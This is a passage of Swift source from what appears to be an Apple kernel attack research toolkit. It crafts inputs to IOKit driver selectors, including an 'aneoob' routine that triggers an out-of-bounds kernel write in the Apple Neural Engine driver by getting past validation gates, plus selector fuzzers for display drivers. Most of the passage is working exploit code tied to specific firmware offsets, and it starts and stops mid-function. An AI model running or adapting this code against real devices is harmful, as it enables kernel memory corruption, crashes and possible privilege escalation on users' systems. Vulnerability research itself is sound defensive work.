        _ = mach_port_insert_right(task, wake, wake, mach_msg_type_name_t(MACH_MSG_TYPE_MAKE_SEND))

        var buf = [UInt8](repeating: 0, count: max(st, 1))
        for (off, val, wdt) in sets {
            var v = val
            for b in 0..<max(wdt, 1) {
                let o = off + b
                if o >= 0 && o < buf.count { buf[o] = UInt8(v & 0xff) }
                v >>= 8
            }
        }
        var scalars = scVals
        while scalars.count < max(sic, 1) { scalars.append(0) }
        var refs = refVals
        while refs.count < 8 { refs.append(UInt64(refs.count)) }
        var out = [UInt64](repeating: 0, count: max(soc, 1))
        var soCnt: UInt32 = UInt32(soc)
        var sOut = [UInt8](repeating: 0, count: max(sos, 1))
        var sosCnt = sos
        let kr: Int32 = scalars.withUnsafeBufferPointer { sp in
            refs.withUnsafeBufferPointer { rp -> Int32 in
                buf.withUnsafeBytes { src -> Int32 in
                    out.withUnsafeMutableBufferPointer { ob -> Int32 in
                        sOut.withUnsafeMutableBytes { dst -> Int32 in
                            let rp2 = UnsafeMutablePointer(mutating: rp.baseAddress!)
                            return callAsync(conn, sel, wake, rp2, UInt32(refs.count),
                                             sp.baseAddress!, UInt32(sic), src.baseAddress!, st,
                                             ob.baseAddress!, &soCnt, dst.baseAddress!, &sosCnt)
                        }
                    }
                }
            }
        }
        var lines = [String(format: "aneprog: %@ sel %d type %d st=%#x si=%d so=%d sos=%#x uid=%d",
                            service, sel, want, st, sic, soc, sos, getuid())]
        lines.append(String(format: "  call -> 0x%08x  (scalars=%d refs=%d sets=%d)",
                            UInt32(bitPattern: kr), scalars.count, refs.count, sets.count))
        lines.append("  scalarOutCnt=\(soCnt) structOutCnt=\(sosCnt)")
        if soc > 0 {
            lines.append("  scalarOut=[" + out.map { String(format: "%#llx", $0) }.joined(separator: ",") + "]")
        }
        var got = 0
        for _ in 0..<4 {
            let cap = 0x1000
            var mb = [UInt8](repeating: 0, count: cap)
            let r: kern_return_t = mb.withUnsafeMutableBytes { (b: UnsafeMutableRawBufferPointer) -> kern_return_t in
                guard let p = b.baseAddress?.assumingMemoryBound(to: mach_msg_header_t.self) else { return KERN_FAILURE }
                p.pointee.msgh_size = mach_msg_size_t(cap)
                p.pointee.msgh_local_port = wake
                p.pointee.msgh_bits = 0
                let opts = mach_msg_option_t(MACH_RCV_MSG) | mach_msg_option_t(MACH_RCV_TIMEOUT)
                return mach_msg(p, opts, 0, mach_msg_size_t(cap), wake,
                                mach_msg_timeout_t(waitMs), mach_port_name_t(0))
            }
            if r == KERN_SUCCESS {
                got += 1
                let hdr = mb.withUnsafeBytes { $0.load(as: mach_msg_header_t.self) }
                let words = mb.withUnsafeBytes { raw -> String in
                    let n = min(10, raw.count / 4)
                    var s: [String] = []
                    for i in 0..<n { s.append(String(format: "%08x", raw.load(fromByteOffset: i * 4, as: UInt32.self))) }
                    return s.joined(separator: " ")
                }
                lines.append(String(format: "  completion #%d: id=0x%x size=%d bits=0x%x [%@]",
                                    got, hdr.msgh_id, Int(hdr.msgh_size), hdr.msgh_bits, words))
                break
            } else {
                break
            }
        }
        if got == 0 { lines.append("  no async completion within \(waitMs) ms") }
        if sos > 0 {
            let nz = sOut.enumerated().filter { $0.element != 0 }
            lines.append("  structureOut nonzero bytes: \(nz.count)")
            if !nz.isEmpty {
                lines.append("    first: " + nz.prefix(16).map { String(format: "+%#x=%02x", $0.offset, $0.element) }.joined(separator: " "))
            }
        }
        return lines.joined(separator: "\n") + "\n"
    }

    /// `anepdesc` — drive ANE_DoProgramCreate (table A sel 2) with real user
    /// descriptor pointers.
    ///
    ///   anepdesc [svc=NAME] [sel=N] [type=T] [dlen=HEX] [plen=HEX]
    ///            [fill=HEX] [d=off:hex[:W],..] [p=off:hex[:W],..]
    ///            [sc=v,..] [so=N] [sos=HEX]
    ///
    /// Allocates a page-aligned descriptor (0xd88 by default) and param block
    /// (0xe8 by default) in this process, patches their user VAs into the
    /// 0x20-byte structure input, and calls the selector synchronously.
    /// The kernel maps the two blobs directly from these user addresses, so
    /// their contents are fully ours to craft.
    private func cmdANEPDesc(args: [String]) -> String {
        var service = "H1xANELoadBalancer"
        var sel: UInt32 = 2
        var want: UInt32 = 4
        var dlen = 0xd88
        var plen = 0xe8
        var soc = 0
        var sos = 0
        var fillDesc = 0
        var dVAOverride: UInt64? = nil
        var pVAOverride: UInt64? = nil
        var scVals: [UInt64] = []
        var dsets: [(Int, UInt64, Int)] = []
        var psets: [(Int, UInt64, Int)] = []
        for a in args {
            if let r = a.range(of: "=") {
                let k = String(a[..<r.lowerBound]); let v = String(a[r.upperBound...])
                switch k {
                case "svc": service = v
                case "sel": sel = UInt32(v) ?? sel
                case "type": want = UInt32(v) ?? want
                case "dlen": dlen = Int(v, radix: 16) ?? Int(v) ?? dlen
                case "plen": plen = Int(v, radix: 16) ?? Int(v) ?? plen
                case "so": soc = Int(v) ?? soc
                case "sos": sos = Int(v, radix: 16) ?? Int(v) ?? sos
                case "fill": fillDesc = Int(v, radix: 16) ?? 0
                case "dva": dVAOverride = UInt64(v, radix: 16)
                case "pva": pVAOverride = UInt64(v, radix: 16)
                case "sc": scVals = v.split(separator: ",").map { UInt64($0, radix: 16) ?? 0 }
                case "d":
                    for item in v.split(separator: ",") {
                        let p = item.split(separator: ":")
                        if p.count >= 2, let off = Int(p[0], radix: 16),
                           let val = UInt64(p[1], radix: 16) {
                            dsets.append((off, val, p.count >= 3 ? (Int(p[2]) ?? 4) : 4))
                        }
                    }
                case "p":
                    for item in v.split(separator: ",") {
                        let p = item.split(separator: ":")
                        if p.count >= 2, let off = Int(p[0], radix: 16),
                           let val = UInt64(p[1], radix: 16) {
                            psets.append((off, val, p.count >= 3 ? (Int(p[2]) ?? 4) : 4))
                        }
                    }
                default: break
                }
            } else if !a.hasPrefix("-") {
                service = a
            }
        }
        if dlen < 0x20 { dlen = 0x20 }
        if plen < 0x20 { plen = 0x20 }

        guard let kit = dlopen("/System/Library/Frameworks/IOKit.framework/IOKit", RTLD_LAZY) else {
            return "anepdesc: dlopen IOKit failed\n"
        }
        defer { dlclose(kit) }
        guard let fMatch = dlsym(kit, "IOServiceMatching"),
              let fGet = dlsym(kit, "IOServiceGetMatchingService"),
              let fOpen = dlsym(kit, "IOServiceOpen"),
              let fClose = dlsym(kit, "IOServiceClose"),
              let fCall = dlsym(kit, "IOConnectCallMethod") else {
            return "anepdesc: dlsym missing\n"
        }
        let ioMatch = unsafeBitCast(fMatch, to:
            (@convention(c) (UnsafePointer<CChar>) -> UnsafeMutableRawPointer?).self)
        let ioGet = unsafeBitCast(fGet, to:
            (@convention(c) (UInt32, UnsafeMutableRawPointer?) -> UInt32).self)
        let ioOpen = unsafeBitCast(fOpen, to:
            (@convention(c) (UInt32, UInt32, UInt32, UnsafeMutablePointer<UInt32>?) -> Int32).self)
        let ioClose = unsafeBitCast(fClose, to: (@convention(c) (UInt32) -> Int32).self)
        typealias CallFn = @convention(c) (UInt32, UInt32,
                                           UnsafePointer<UInt64>?, UInt32,
                                           UnsafeRawPointer?, Int,
                                           UnsafeMutablePointer<UInt64>?, UnsafeMutablePointer<UInt32>?,
                                           UnsafeMutableRawPointer?, UnsafeMutablePointer<Int>?) -> Int32
        let call = unsafeBitCast(fCall, to: CallFn.self)
        let task = mach_task_self_

        guard let dict = ioMatch(service) else { return "anepdesc: IOServiceMatching failed\n" }
        let svc = ioGet(0, dict as UnsafeMutableRawPointer?)
        if svc == 0 { return "anepdesc: \(service) not present\n" }
        var conn: UInt32 = 0
        let okr = ioOpen(svc, task, want, &conn)
        if okr != 0 || conn == 0 {
            return String(format: "anepdesc: open %@ type %d failed 0x%08x\n",
                          service, want, UInt32(bitPattern: okr))
        }
        defer { _ = ioClose(conn) }

        // Page-aligned so the kernel's alignment check on the descriptor
        // address passes. Keep the mapping at least one page.
        let cap = max(dlen, 0x1000)
        let pcap = max(plen, 0x1000)
        let desc = UnsafeMutableRawPointer.allocate(byteCount: cap, alignment: 0x1000)
        let param = UnsafeMutableRawPointer.allocate(byteCount: pcap, alignment: 0x1000)
        defer { desc.deallocate(); param.deallocate() }
        memset(desc, Int32(fillDesc & 0xff), cap)
        memset(param, Int32(fillDesc & 0xff), pcap)
        let db = desc.assumingMemoryBound(to: UInt8.self)
        let pb = param.assumingMemoryBound(to: UInt8.self)
        // Baseline overrides: VA=0 (passes alignment), size=0x1000 (passes size check),
        // flags&1=0 (uses device-limit path in 0x89c5e74). Overridden by d= args.
        for i in 0..<8 { db[i] = 0 }
        db[8] = 0x00; db[9] = 0x10; for i in 10..<16 { db[i] = 0 }
        db[0xd85] = 0x00
        for (off, val, wdt) in dsets {
            var v = val
            for i in 0..<max(wdt, 1) where off + i >= 0 && off + i < dlen {
                db[off + i] = UInt8(v & 0xff); v >>= 8
            }
        }
        for (off, val, wdt) in psets {
            var v = val
            for i in 0..<max(wdt, 1) where off + i >= 0 && off + i < plen {
                pb[off + i] = UInt8(v & 0xff); v >>= 8
            }
        }

        // The kernel-side handler (ANE_DoProgramCreate) reads structureInput
        // as a 2-element {userVA, size} descriptor array and rejects anything
        // whose sizes are not exactly 0xd88 / 0xe8:
        //   [0x00] desc VA   [0x08] 0xd88
        //   [0x10] param VA  [0x18] 0xe8
        var si = [UInt8](repeating: 0, count: 0x20)
        let dAddr = dVAOverride ?? UInt64(UInt(bitPattern: desc))
        let pAddr = pVAOverride ?? UInt64(UInt(bitPattern: param))
        for i in 0..<8 {
            si[i] = UInt8((dAddr >> (8 * UInt64(i))) & 0xff)
            si[0x10 + i] = UInt8((pAddr >> (8 * UInt64(i))) & 0xff)
        }
        let dSz = UInt64(dlen)
        let pSz = UInt64(plen)
        for i in 0..<8 {
            si[0x08 + i] = UInt8((dSz >> (8 * UInt64(i))) & 0xff)
            si[0x18 + i] = UInt8((pSz >> (8 * UInt64(i))) & 0xff)
        }

        var scalars = scVals
        var out = [UInt64](repeating: 0, count: max(soc, 1))
        var soCnt: UInt32 = UInt32(soc)
        var sOut = [UInt8](repeating: 0, count: max(sos, 1))
        var sosCnt = sos
        let kr: Int32 = scalars.withUnsafeBufferPointer { sp in
            si.withUnsafeBytes { sb in
                out.withUnsafeMutableBufferPointer { ob in
                    sOut.withUnsafeMutableBytes { sto in
                        call(conn, sel, sp.baseAddress, UInt32(scalars.count),
                             sb.baseAddress, sb.count,
                             ob.baseAddress, &soCnt,
                             sto.baseAddress, &sosCnt)
                    }
                }
            }
        }
        var lines = [String(format: "anepdesc: %@ sel %d type %d dlen=%#x plen=%#x desc=%#llx param=%#llx uid=%d",
                            service, sel, want, dlen, plen, dAddr, pAddr, getuid())]
        lines.append(String(format: "  call -> 0x%08x  scalars=%d",
                            UInt32(bitPattern: kr), scalars.count))
        lines.append("  scalarOutCnt=\(soCnt) structOutCnt=\(sosCnt)")
        lines.append("  si=" + si.map { String(format: "%02x", $0) }.joined())
        if soc > 0 {
            lines.append("  scalarOut=[" + out.map { String(format: "%#llx", $0) }.joined(separator: ",") + "]")
        }
        if sos > 0 {
            let nz = sOut.enumerated().filter { $0.element != 0 }
            lines.append("  structOut nonzero=\(nz.count)" + (nz.isEmpty ? "" :
                " first: " + nz.prefix(16).map { String(format: "+%#x=%02x", $0.offset, $0.element) }.joined(separator: " ")))
        }
        return lines.joined(separator: "\n") + "\n"
    }

    /// `aneoob` — ANE PIBMI OOB trigger [24A446, O-code].
    ///
    ///   aneoob [type=T] [lc=N] [fill=HEX] [d=off:v:W,..] [p=off:v:W,..]
    ///
    /// Opens H1xANELoadBalancer at type T (default 1).
    /// Step 1: sel 2 (DoProgramCreate) with 0xd88 desc + 0xe8 param (same as anepdesc).
    /// Step 2: if sel 2 kr==0, calls sel 5 (B5/PIBMI) on the SAME connection:
    ///   - scalar[0] = 0  (bypasses B5 ccmp error gate regardless of PIBMI retval)
    ///   - 0x828-byte structInput with [+0x810] = lc (inner loop count → program_obj[+0x1090])
    ///
    /// OOB trigger: processInputBufferMappingInfo inner fn 0x89cef88 uses
    ///   obj[slot*0xb40 + loop*4 + 0x204] as array index without bounds check vs device[+0x48].
    ///   Active when outer loop (program_obj[+0x81c]) >= 1 AND inner loop (program_obj[+0x1090]) >= 1.
    private func cmdANEOOB(args: [String]) -> String {
        var openType: UInt32 = 1
        var loopCount: UInt32 = 0x20
        var fillDesc = 0
        var createSel: UInt32 = 2  // A-table DoProgramCreate selector (2 or 3)
        var innerVA = false
        var memoryKind = "iosurface"
        var dsets: [(Int, UInt64, Int)] = []
        var psets: [(Int, UInt64, Int)] = []
        for a in args {
            if let r = a.range(of: "=") {
                let k = String(a[..<r.lowerBound]); let v = String(a[r.upperBound...])
                switch k {
                case "type": openType = UInt32(v) ?? openType
                case "sel": createSel = UInt32(v) ?? createSel
                case "lc":
                    let raw = UInt32(v, radix: 16) ?? UInt32(v) ?? loopCount
                    loopCount = raw == 0 ? 1 : min(raw, 0x80)
                case "fill": fillDesc = Int(v, radix: 16) ?? 0
                case "inner": innerVA = (v == "va" || v == "1" || v == "true")
                case "mem": memoryKind = v.lowercased()
                case "d":
                    for item in v.split(separator: ",") {
                        let p = item.split(separator: ":")
                        if p.count >= 2, let off = Int(p[0], radix: 16),
                           let val = UInt64(p[1], radix: 16) {
                            dsets.append((off, val, p.count >= 3 ? (Int(p[2]) ?? 4) : 4))
                        }
                    }
                case "p":
                    for item in v.split(separator: ",") {
                        let p = item.split(separator: ":")
                        if p.count >= 2, let off = Int(p[0], radix: 16),
                           let val = UInt64(p[1], radix: 16) {
                            psets.append((off, val, p.count >= 3 ? (Int(p[2]) ?? 4) : 4))
                        }
                    }
                default: break
                }
            }
        }

        guard let kit = dlopen("/System/Library/Frameworks/IOKit.framework/IOKit", RTLD_LAZY) else {
            return "aneoob: dlopen IOKit failed\n"
        }
        defer { dlclose(kit) }
        guard let fMatch = dlsym(kit, "IOServiceMatching"),
              let fGet = dlsym(kit, "IOServiceGetMatchingService"),
              let fOpen = dlsym(kit, "IOServiceOpen"),
              let fClose = dlsym(kit, "IOServiceClose"),
              let fCall = dlsym(kit, "IOConnectCallMethod") else {
            return "aneoob: dlsym missing\n"
        }
        let ioMatch = unsafeBitCast(fMatch, to:
            (@convention(c) (UnsafePointer<CChar>) -> UnsafeMutableRawPointer?).self)
        let ioGet = unsafeBitCast(fGet, to:
            (@convention(c) (UInt32, UnsafeMutableRawPointer?) -> UInt32).self)
        let ioOpen = unsafeBitCast(fOpen, to:
            (@convention(c) (UInt32, UInt32, UInt32, UnsafeMutablePointer<UInt32>?) -> Int32).self)
        let ioClose = unsafeBitCast(fClose, to: (@convention(c) (UInt32) -> Int32).self)
        typealias CallFn = @convention(c) (UInt32, UInt32,
                                           UnsafePointer<UInt64>?, UInt32,
                                           UnsafeRawPointer?, Int,
                                           UnsafeMutablePointer<UInt64>?, UnsafeMutablePointer<UInt32>?,
                                           UnsafeMutableRawPointer?, UnsafeMutablePointer<Int>?) -> Int32
        let call = unsafeBitCast(fCall, to: CallFn.self)
        let task = mach_task_self_

        guard let dict = ioMatch("H1xANELoadBalancer") else {
            return "aneoob: IOServiceMatching failed\n"
        }
        let svc = ioGet(0, dict as UnsafeMutableRawPointer?)
        if svc == 0 { return "aneoob: H1xANELoadBalancer not present\n" }
        var conn: UInt32 = 0
        let okr = ioOpen(svc, task, openType, &conn)
        if okr != 0 || conn == 0 {
            return String(format: "aneoob: open type %d failed 0x%08x\n", openType, UInt32(bitPattern: okr))
        }
        // No defer close — we keep conn alive across both calls.

        var lines = [String(format: "aneoob: H1xANELoadBalancer type %d conn=0x%x uid=%d lc=0x%x fill=0x%x",
                            openType, conn, getuid(), loopCount, fillDesc)]

        // --- Step 0: DoProgramConnectANE (sel 0, A/B-table) ---
        // Table A/B sel0: si=0 sti=0x88 so=0 sto=0x88
        // sel0 calls OpenSession(session_object, output_ptr) which initialises
        // session_object[0x30] = calling task.  Without this, session_object[0x30]
        // is NULL and withAddressRange in DoProgramCreate gets a NULL task pointer,
        // producing an IOMemoryMap whose getVirtualAddress()==0 → validator cbz x1
        // fires → kIOReturnBadArgument.
        var si0 = [UInt8](repeating: 0, count: 0x88)
        var so0 = [UInt8](repeating: 0, count: 0x88)
        var dummy64_0: UInt32 = 0; var dummy0sz = 0x88
        let noScalarsArr = [UInt64]()
        let kr0: Int32 = noScalarsArr.withUnsafeBufferPointer { sp0 in
            si0.withUnsafeBytes { sb0 in
                so0.withUnsafeMutableBytes { ob0 in
                    call(conn, 0, sp0.baseAddress, 0,
                         sb0.baseAddress, sb0.count,
                         nil, &dummy64_0,
                         ob0.baseAddress, &dummy0sz)
                }
            }
        }
        lines.append(String(format: "  sel0 (DoProgramConnectANE): kr=0x%08x outputSz=%d",
                            UInt32(bitPattern: kr0), dummy0sz))
        // Log the first 16 bytes of the sel0 output for diagnostics
        let so0nonzero = so0.enumerated().filter { $0.element != 0 }
        lines.append("  sel0 out nonzero=\(so0nonzero.count)"
            + (so0nonzero.isEmpty ? "" : " first: "
               + so0nonzero.prefix(8).map { String(format: "+0x%x=%02x", $0.offset, $0.element) }.joined(separator: " ")))
        if kr0 != 0 {
            _ = ioClose(conn)
            lines.append(String(format: "  sel0 failed — aborting (need DoProgramConnectANE to init session task)"))
            return lines.joined(separator: "\n") + "\n"
        }

        // --- Step 1: DoProgramCreate (sel 2, A-table) ---
        let dlen = 0xd88; let plen = 0xe8
        let fillByte = Int32(fillDesc != 0 ? (fillDesc & 0xff) : 0x01)
        var surfKit: UnsafeMutableRawPointer? = nil
        var dSurf: UnsafeMutableRawPointer? = nil
        var pSurf: UnsafeMutableRawPointer? = nil
        var desc: UnsafeMutableRawPointer
        var param: UnsafeMutableRawPointer
        var anonDesc = false
        if memoryKind == "anon" || memoryKind == "mmap" {
            let d = mmap(nil, 0x1000, PROT_READ | PROT_WRITE, MAP_ANON | MAP_PRIVATE, -1, 0)
            let p = mmap(nil, 0x1000, PROT_READ | PROT_WRITE, MAP_ANON | MAP_PRIVATE, -1, 0)
            guard d != MAP_FAILED, p != MAP_FAILED else {
                if d != MAP_FAILED { munmap(d, 0x1000) }
                if p != MAP_FAILED { munmap(p, 0x1000) }
                _ = ioClose(conn)
                return "aneoob: anonymous mmap failed\n"
            }
            desc = d!; param = p!; anonDesc = true
            _ = mlock(desc, 0x1000); _ = mlock(param, 0x1000)
            lines.append("  buffers: anonymous mmap + mlock")
        } else {
            // IOSurface-backed buffers: pre-wired, kernel-accessible physical pages.
            guard let sk = dlopen("/System/Library/Frameworks/IOSurface.framework/IOSurface", RTLD_LAZY),
                  let fSurfCreate = dlsym(sk, "IOSurfaceCreate"),
                  let fSurfLock   = dlsym(sk, "IOSurfaceLock"),
                  let fSurfUnlock = dlsym(sk, "IOSurfaceUnlock"),
                  let fSurfBase   = dlsym(sk, "IOSurfaceGetBaseAddress")
            else {
                _ = ioClose(conn)
                return "aneoob: dlsym IOSurface symbols failed\n"
            }
            surfKit = sk
            let surfCreate = unsafeBitCast(fSurfCreate, to:
                (@convention(c) (CFDictionary) -> UnsafeMutableRawPointer?).self)
            let surfLock = unsafeBitCast(fSurfLock, to:
                (@convention(c) (UnsafeMutableRawPointer, UInt32, UnsafeMutablePointer<Int32>?) -> Int32).self)
            let surfBase = unsafeBitCast(fSurfBase, to:
                (@convention(c) (UnsafeMutableRawPointer) -> UnsafeMutableRawPointer?).self)
            let dProps: [String: Any] = [
                "IOSurfaceWidth": 0x1000, "IOSurfaceHeight": 1,
                "IOSurfaceBytesPerElement": 1, "IOSurfaceAllocSize": 0x1000,
            ]
            let pProps: [String: Any] = [
                "IOSurfaceWidth": 0x1000, "IOSurfaceHeight": 1,
                "IOSurfaceBytesPerElement": 1, "IOSurfaceAllocSize": 0x1000,
            ]
            guard let ds = surfCreate(dProps as CFDictionary),
                  let ps = surfCreate(pProps as CFDictionary),
                  let dbase = surfBase(ds), let pbase = surfBase(ps) else {
                dlclose(sk)
                _ = ioClose(conn)
                return "aneoob: IOSurfaceCreate/base failed\n"
            }
            dSurf = ds; pSurf = ps; desc = dbase; param = pbase
            _ = surfLock(ds, 0, nil); _ = surfLock(ps, 0, nil)
            lines.append("  buffers: IOSurface-backed (pre-wired kernel-accessible)")
        }
        memset(desc, fillByte, 0x1000)
        memset(param, fillByte, 0x1000)
        let db = desc.assumingMemoryBound(to: UInt8.self)
        let pb = param.assumingMemoryBound(to: UInt8.self)
        // The inner descriptor begins with a VA/size pair.  Keep the historical
        // zero-VA form as the default, but allow a live comparison using the
        // actual IOSurface mapping; this distinguishes a null/zero sentinel
        // from a real user mapping without changing the downstream trigger.
        let innerAddr = innerVA ? UInt64(UInt(bitPattern: desc)) : 0
        for i in 0..<8  { db[i] = UInt8((innerAddr >> (8 * UInt64(i))) & 0xff) }
        // [8..15] is the inner mapping size field.
        db[8] = 0x00; db[9] = 0x10
        for i in 10..<16 { db[i] = 0 }
        db[0xd85] = 0x00
        for (off, val, wdt) in dsets {
            var v = val
            for i in 0..<max(wdt, 1) where off + i >= 0 && off + i < dlen {
                db[off + i] = UInt8(v & 0xff); v >>= 8
            }
        }
        for (off, val, wdt) in psets {
            var v = val
            for i in 0..<max(wdt, 1) where off + i >= 0 && off + i < plen {
                pb[off + i] = UInt8(v & 0xff); v >>= 8
            }
        }

        let dAddr = UInt64(UInt(bitPattern: desc))
        let pAddr = UInt64(UInt(bitPattern: param))
        var si2 = [UInt8](repeating: 0, count: 0x20)
        for i in 0..<8 {
            si2[i]        = UInt8((dAddr >> (8 * UInt64(i))) & 0xff)
            si2[0x10 + i] = UInt8((pAddr >> (8 * UInt64(i))) & 0xff)
        }
        let dSz = UInt64(dlen); let pSz = UInt64(plen)
        for i in 0..<8 {
            si2[0x08 + i] = UInt8((dSz >> (8 * UInt64(i))) & 0xff)
            si2[0x18 + i] = UInt8((pSz >> (8 * UInt64(i))) & 0xff)
        }
        var noScalars = [UInt64](); var dummy64: UInt32 = 0; var dummySz = 0
        let kr2: Int32 = noScalars.withUnsafeBufferPointer { sp in
            si2.withUnsafeBytes { sb in
                call(conn, createSel, sp.baseAddress, 0, sb.baseAddress, sb.count,
                     nil, &dummy64, nil, &dummySz)
            }
        }
        lines.append(String(format: "  sel%u (DoProgramCreate): kr=0x%08x  desc=%#llx param=%#llx fill=0x%02x inner=%@",
                            createSel, UInt32(bitPattern: kr2), dAddr, pAddr, fillByte,
                            innerVA ? "va" : "zero"))
        if anonDesc {
            _ = munlock(desc, 0x1000); _ = munlock(param, 0x1000)
            _ = munmap(desc, 0x1000); _ = munmap(param, 0x1000)
        } else if let sk = surfKit, let ds = dSurf, let ps = pSurf,
                  let fSurfUnlock = dlsym(sk, "IOSurfaceUnlock") {
            let surfUnlock = unsafeBitCast(fSurfUnlock, to:
                (@convention(c) (UnsafeMutableRawPointer, UInt32, UnsafeMutablePointer<Int32>?) -> Int32).self)
            _ = surfUnlock(ds, 0, nil); _ = surfUnlock(ps, 0, nil)
        }

        guard kr2 == 0 else {
            if let sk = surfKit { dlclose(sk) }
            _ = ioClose(conn)
            lines.append(String(format: "  sel%u failed 0x%08x — map getVirtualAddress still zero or desc wrong",
                createSel, UInt32(bitPattern: kr2)))
            return lines.joined(separator: "\n") + "\n"
        }
        if let sk = surfKit { dlclose(sk) }

        // --- Step 2: B5/PIBMI (sel 5, B-table) on the SAME connection ---
        // scalar[0] = 0 → B5 ccmp gate always takes success path regardless of PIBMI retval.
        // input[+0x810] = loopCount → stored to program_obj[+0x1090] (inner loop count).
        // inner loop: obj[slot*0xb40 + loop*4 + 0x204] used as array index vs device[+0x48].
        var b5Struct = [UInt8](repeating: 0, count: 0x828)
        // Write loopCount (u32 LE) at offset 0x810
        b5Struct[0x810] = UInt8(loopCount & 0xff)
        b5Struct[0x811] = UInt8((loopCount >> 8) & 0xff)
        b5Struct[0x812] = UInt8((loopCount >> 16) & 0xff)
        b5Struct[0x813] = UInt8((loopCount >> 24) & 0xff)
        var sc5: [UInt64] = [0]  // scalar[0] = 0
        var dummy64b: UInt32 = 0; var dummySzb = 0
        let kr5: Int32 = sc5.withUnsafeBufferPointer { sp in
            b5Struct.withUnsafeBytes { sb in
                call(conn, 5, sp.baseAddress, 1, sb.baseAddress, sb.count,
                     nil, &dummy64b, nil, &dummySzb)
            }
        }
        lines.append(String(format: "  sel5 (B5/PIBMI): kr=0x%08x  lc=0x%x  b5struct[0x810]=0x%08x",
                            UInt32(bitPattern: kr5), loopCount, loopCount))
        lines.append(String(format: "  outer-loop active: program_obj[+0x81c] must be >=1 (set by descriptor content)"))
        if kr5 == 0 {
            lines.append("  B5 returned SUCCESS — OOB write path may have executed (check for panic/corruption)")
        } else if kr5 == Int32(bitPattern: 0xe00002f0) {
            lines.append("  B5 returned kIOReturnInvalid (0xe00002f0) — program_obj may have outer loop=0")
        } else if kr5 == Int32(bitPattern: 0xe00002c2) {
            lines.append("  B5 returned kIOReturnBadArgument — gate rejected input[+0x810] (must be <0x81)")
        } else {
            lines.append(String(format: "  B5 returned unexpected 0x%08x", UInt32(bitPattern: kr5)))
        }

        _ = ioClose(conn)
        return lines.joined(separator: "\n") + "\n"
    }

    /// IMF dispatch @ 0x8032560 on 24A446 KC — pins from lab/kc/imf_selector_map.py [O].
    private func cmdIMFFuzz(args: [String]) -> String {
        let name = args.first ?? "IOMobileFramebuffer"
        let probes: [(Int, Int, Int, Int, Int)] = [
            (0, 3, 0, 0, 0), (1, 0, 0, 0, 0), (2, 0, 0, 0, 0), (3, 2, 0, 1, 0),
            (4, 0, 0, 1, 0), (5, 0, 0x6e0, 0, 0), (6, 3, 0, 0, 0), (7, 0, 0, 1, 0),
            (8, 0, 0, 2, 0), (9, 2, 0, 0, 0), (10, 1, 0, 0, 0), (11, 2, 0, 0, 0),
            (12, 1, 0, 0, 0), (13, 1, 0, 0, 0), (14, 2, 0, 1, 0), (15, 2, 0, 1, 0),
            (16, 1, 0, 0, 0), (17, 0, 0xc0c, 0, 0), (18, 0, 0, 1, 0), (19, 1, 0, 0, 0),
            (20, 2, 0, 0, 0), (21, 2, 0, 0, 0), (22, 1, 0, 0, 0), (23, 2, 0, 0, 0),
            (24, 0, 0, 0, 0x10), (25, 0, 0, 1, 0), (26, 0, 0, 0, 0), (27, 0, 0, 0, 0xc0c),
            (28, 0, 0, 1, 0), (29, 0, 0, 0, 8), (30, 1, 0, 0, 0), (31, 1, 0, 0, 0),
            (32, 2, 0, 0, 0), (33, 1, 0, 0, 0), (34, 1, 0, 0, 0), (35, 1, 0, 0, 0),
        ]
        return ioExactMethodProbe(service: name, label: "imffuzz", probes: probes)
    }

    private func cmdIMFBringup(args: [String]) -> String {
        // Census: IOMobileFramebuffer name often fails; display chain is AppleCLCD2 [O].
        let name = args.first ?? "AppleCLCD2"
        guard let kit = dlopen("/System/Library/Frameworks/IOKit.framework/IOKit", RTLD_LAZY) else {
            return "imfbringup: dlopen IOKit failed\n"
        }
        defer { dlclose(kit) }
        guard let fMatch = dlsym(kit, "IOServiceMatching"),
              let fGet = dlsym(kit, "IOServiceGetMatchingService"),
              let fOpen = dlsym(kit, "IOServiceOpen"),
              let fClose = dlsym(kit, "IOServiceClose"),
              let fTask = dlsym(kit, "mach_task_self_"),
              let fCM = dlsym(kit, "IOConnectCallMethod") else {
            return "imfbringup: dlsym missing\n"
        }
        let ioMatch = unsafeBitCast(fMatch, to:
            (@convention(c) (UnsafePointer<CChar>) -> UnsafeMutableRawPointer?).self)
        let ioGet = unsafeBitCast(fGet, to:
            (@convention(c) (UInt32, UnsafeMutableRawPointer?) -> UInt32).self)
        let ioOpen = unsafeBitCast(fOpen, to:
            (@convention(c) (UInt32, UInt32, UInt32, UnsafeMutablePointer<UInt32>?) -> Int32).self)
        let ioClose = unsafeBitCast(fClose, to: (@convention(c) (UInt32) -> Int32).self)
        let task = fTask.assumingMemoryBound(to: UInt32.self).pointee
        typealias CMFn = @convention(c) (UInt32, UInt32, UnsafePointer<UInt64>?, UInt32,
                                         UnsafeRawPointer?, Int, UnsafeMutablePointer<UInt64>?,
                                         UnsafeMutablePointer<UInt32>?, UnsafeMutableRawPointer?,
                                         UnsafeMutablePointer<Int>?) -> Int32
        let call = unsafeBitCast(fCM, to: CMFn.self)

        guard let dict = ioMatch(name) else { return "imfbringup: matching failed\n" }
        let svc = ioGet(0, dict as UnsafeMutableRawPointer?)
        if svc == 0 { return "imfbringup: service missing\n" }
        var conn: UInt32 = 0
        var openType: UInt32 = 0
        var opened = false
        for t: UInt32 in 0...3 {
            conn = 0
            if ioOpen(svc, task, t, &conn) == 0 && conn != 0 { openType = t; opened = true; break }
        }
        if !opened { return "imfbringup: cannot open \(name)\n" }
        defer { _ = ioClose(conn) }

        func imfCall(sel: UInt32, si: UInt32, st: Int, soc: UInt32, sos: Int,
                     inScalars: [UInt64] = []) -> (Int32, [UInt64]) {
            var input = [UInt64](repeating: 0, count: max(Int(si), 1))
            for (i, v) in inScalars.prefix(Int(si)).enumerated() { input[i] = v }
            var sIn = [UInt8](repeating: 0, count: max(st, 1))
            var sOut = [UInt8](repeating: 0, count: max(sos, 1))
            var out = [UInt64](repeating: 0, count: max(Int(soc), 1))
            var soCnt: UInt32 = soc
            var stoCnt = sos
            let kr = sIn.withUnsafeBytes { src -> Int32 in
                sOut.withUnsafeMutableBytes { dst -> Int32 in
                    call(conn, sel, input, si,
                         st > 0 ? src.baseAddress! : nil, st, &out, &soCnt,
                         sos > 0 ? dst.baseAddress! : nil, &stoCnt)
                }
            }
            return (kr, out)
        }

        var lines = ["imfbringup: \(name) type \(openType) uid=\(getuid())"]
        let steps: [(UInt32, UInt32, Int, UInt32, Int, [UInt64])] = [
            (4, 0, 0, 1, 0, []), (7, 0, 0, 1, 0, []), (8, 0, 0, 2, 0, []),
        ]
        var token: UInt64 = 0
        var dispW: UInt32 = 0
        var dispH: UInt32 = 0
